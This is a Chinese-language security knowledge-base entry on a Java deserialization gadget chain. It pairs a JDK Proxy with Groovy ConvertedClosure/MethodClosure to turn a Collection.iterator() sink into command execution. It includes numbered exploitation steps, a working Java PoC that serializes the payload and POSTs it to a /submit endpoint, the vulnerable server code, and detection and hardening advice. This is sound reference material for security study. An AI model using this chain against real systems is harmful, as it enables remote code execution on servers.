---
id: web-java-deser-collection-iterator-proxy-groovy-methodclosure
title: Java 反序列化应用 sink 调 Collection.iterator：Proxy + Groovy ConvertedClosure/MethodClosure 适配执行命令
type: scenario
domain: web
path: web/java/deserialization
technique: java-deser-collection-iterator-proxy-groovy
tags:
- java
- deserialization
- gadget
- groovy
- dynamic-proxy
- methodclosure
- convertedclosure
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1267
  verified_at: '2026-12-14T19:48:10+08:00'
  notes: 已对照原文核对：Submission.toString的for-each调Collection.iterator作sink、自定义匿名类ClassNotFoundException失败对照、Proxy+Groovy ConvertedClosure/MethodClosure组合服务端已有类执行命令均与原文一致（原文无图片）；原文仅演示依赖groovy-all 2.4.0，未给受影响版本区间
url: /docs/web/java/deserialization/web-java-deser-collection-iterator-proxy-groovy-methodclosure/
draft: false
kb_aliases:
- Collection 接口反序列化利用
- Proxy ConvertedClosure iterator
- Groovy MethodClosure 应用 sink
- 反序列化 sink 适配 gadget
- 动态代理替换集合字段
---

## 一句话结论

当 Java 反序列化入口还原对象后调用其 `Collection` 字段的 `iterator()`（例如 `toString()` 中的 for-each 遍历），攻击者无法直接上传自定义类（服务端 classpath 没有该类会 `ClassNotFoundException`），但可以用 JDK 自带的 `java.lang.reflect.Proxy` 生成 `Collection` 代理，把 `InvocationHandler` 设为 Groovy 的 `ConvertedClosure(MethodClosure(cmd, "execute"), "iterator")`；服务端调用 `iterator()` 时即经 `ConversionHandler.invoke → ConvertedClosure.invokeCustom → Closure.call → MethodClosure.doCall → InvokerHelper.invokeMethod` 执行任意命令。

## 原理

- **类字节码不在流里**：Java 序列化只保存对象图与类描述，反序列化时由服务端 classloader 按类名从 classpath 查找字节码。客户端自定义的匿名 `ArrayList` 子类（如 `Client$1`）不在服务端 classpath，服务端抛 `ClassNotFoundException`，所以利用必须组合服务端已有类。
- **多态放大**：应用类 `Submission` 的字段声明为 `Collection<String> values`，反序列化按流中实际类型实例化；服务端 `toString()` 的 `for (String entry : values)` 隐式调用 `values.iterator()`，任何实现该接口的对象都会被调用，这是可控的 sink。
- **动态代理桥接**：`java.lang.reflect.Proxy` 可序列化且在 JDK 中；Proxy 实例的接口方法调用会分发到 `InvocationHandler.invoke`。
- **Groovy 闭包执行**：`ConvertedClosure` 继承 `ConversionHandler` 并实现 `Serializable`；构造参数 `(Closure, methodName)` 中 `methodName="iterator"` 时，`invokeCustom` 在方法名匹配后调用 `Closure.call`。`MethodClosure(owner, method)` 的 `doCall` 调用 `InvokerHelper.invokeMethod(owner, method, args)`；`owner` 为命令字符串、`method="execute"` 时走 Groovy `String.execute()` → `ProcessGroovyMethods.execute` → `Runtime.exec`。
- 整条链只组合服务端已有类（JDK Proxy + Groovy runtime），不需要上传字节码；原文以 groovy-all 2.4.0 依赖演示，成功在服务端启动计算器。

## 触发条件

- 存在 Java 原生反序列化入口（`ObjectInputStream.readObject` 等），且反序列化后的业务逻辑会调用对象的 `Collection` 方法（`iterator`/`toString`/`equals`/`hashCode`/`size` 等）。
- 应用类把集合字段声明为接口/父类型（如 `Collection`），攻击者可把实际类型替换为动态代理。
- classpath 含可被滥用的 Groovy runtime（如 `groovy-all`），`ConvertedClosure`/`MethodClosure` 未被 JEP 290 过滤器或黑名单拦截。
- 服务端进程权限决定命令执行权限（原文计算器以服务端运行用户身份启动）。

## 利用步骤

1. 分析反序列化 sink：服务端 `readObject` 后对对象做了什么（原文 `Submission.toString()` → for-each → `Collection.iterator()`）。
2. 确认服务端依赖中存在 Groovy（如 `groovy-all` 2.4.0），且类可被反序列化实例化。
3. 构造 `MethodClosure(command, "execute")` 与 `ConvertedClosure(methodClosure, "iterator")`。
4. 用 `Proxy.newProxyInstance(classloader, new Class[]{Collection.class}, convertedClosure)` 生成集合代理，作为 `Submission.values`。
5. 序列化 `Submission` 并 POST 到反序列化接口（原文 `/submit`）；服务端 `toString()` 遍历集合时调用 `iterator()` 触发命令。
6. 若需隐身，处理利用成功后的异常输出（原文提到即使成功也会打印异常）。

## PoC

```java
private static Collection<String> makeExploitCollection() {
    MethodClosure methodClosure =
        new MethodClosure("/Applications/Calculator.app/Contents/MacOS/Calculator", "execute");
    ConvertedClosure iteratorHandler = new ConvertedClosure(methodClosure, "iterator");
    Collection exploitCollection = (Collection) Proxy.newProxyInstance(
        Client.class.getClassLoader(), new Class<?>[]{Collection.class}, iteratorHandler);
    return exploitCollection;
}

Submission submission = new Submission(makeExploitCollection());
ByteArrayOutputStream bos = new ByteArrayOutputStream();
new ObjectOutputStream(bos).writeObject(submission);
// 将 bos.toByteArray() POST 到服务端 /submit
```

服务端 sink（存在缺陷的形态）：

```java
@PostMapping("/submit")
public String submit(HttpServletRequest requestEntity) throws IOException, ClassNotFoundException {
    byte[] bytes = IOUtils.toByteArray(requestEntity.getInputStream());
    ObjectInputStream stream = new ObjectInputStream(new ByteArrayInputStream(bytes));
    Submission submission = (Submission) stream.readObject();
    return submission.toString();   // for (String entry : values) -> values.iterator()
}
```

## 变体与关联

- 关联：[[web-java-deser-groovy1-annotationinvocationhandler-convertedclosure-methodclosure]]（ysoserial Groovy1：AnnotationInvocationHandler.readObject → Map 代理 entrySet；本卡是应用自定义 sink 调 Collection.iterator，用 Proxy 直接替换集合字段）。
- 关联：[[web-java-deser-hessian-groovy-gstring-chain]]（Hessian GString.hashCode → Closure.call 的同类 Groovy 闭包滥用）。
- 变体：`methodName` 换成 sink 实际调用的方法（`size`/`contains`/`hashCode`/`equals`）；接口换成 `Map`/`List`/`Iterable`；`MethodClosure` 的 owner/method 可调用任意方法做二次跳板。
- 边界：服务端禁用 Java 原生序列化、启用 JEP 290 类过滤器、移除 Groovy 依赖或升级到带防护的版本、集合字段使用具体 final 类时，该链不成立。

## 检测与防御

- 检测：反序列化流量中出现 `org.codehaus.groovy.runtime.ConvertedClosure`/`MethodClosure`/`InvokerHelper`、`com.sun.proxy.$Proxy` 等类名；Java 进程派生计算器/cmd/bash 等子进程；反序列化接口出现 `ClassNotFoundException` 探测。
- 防御：避免 Java 原生序列化，改用 JSON 等受限格式；反序列化入口设置 JEP 290 `ObjectInputFilter` 类白名单；移除不必要的 Groovy 依赖并保持更新；对集合字段使用具体 final 类型并在反序列化后校验。
- 加固：服务端最小权限运行；监控反序列化异常与 `Runtime.exec`/`ProcessGroovyMethods` 调用栈；对外部输入做严格类型与长度校验。
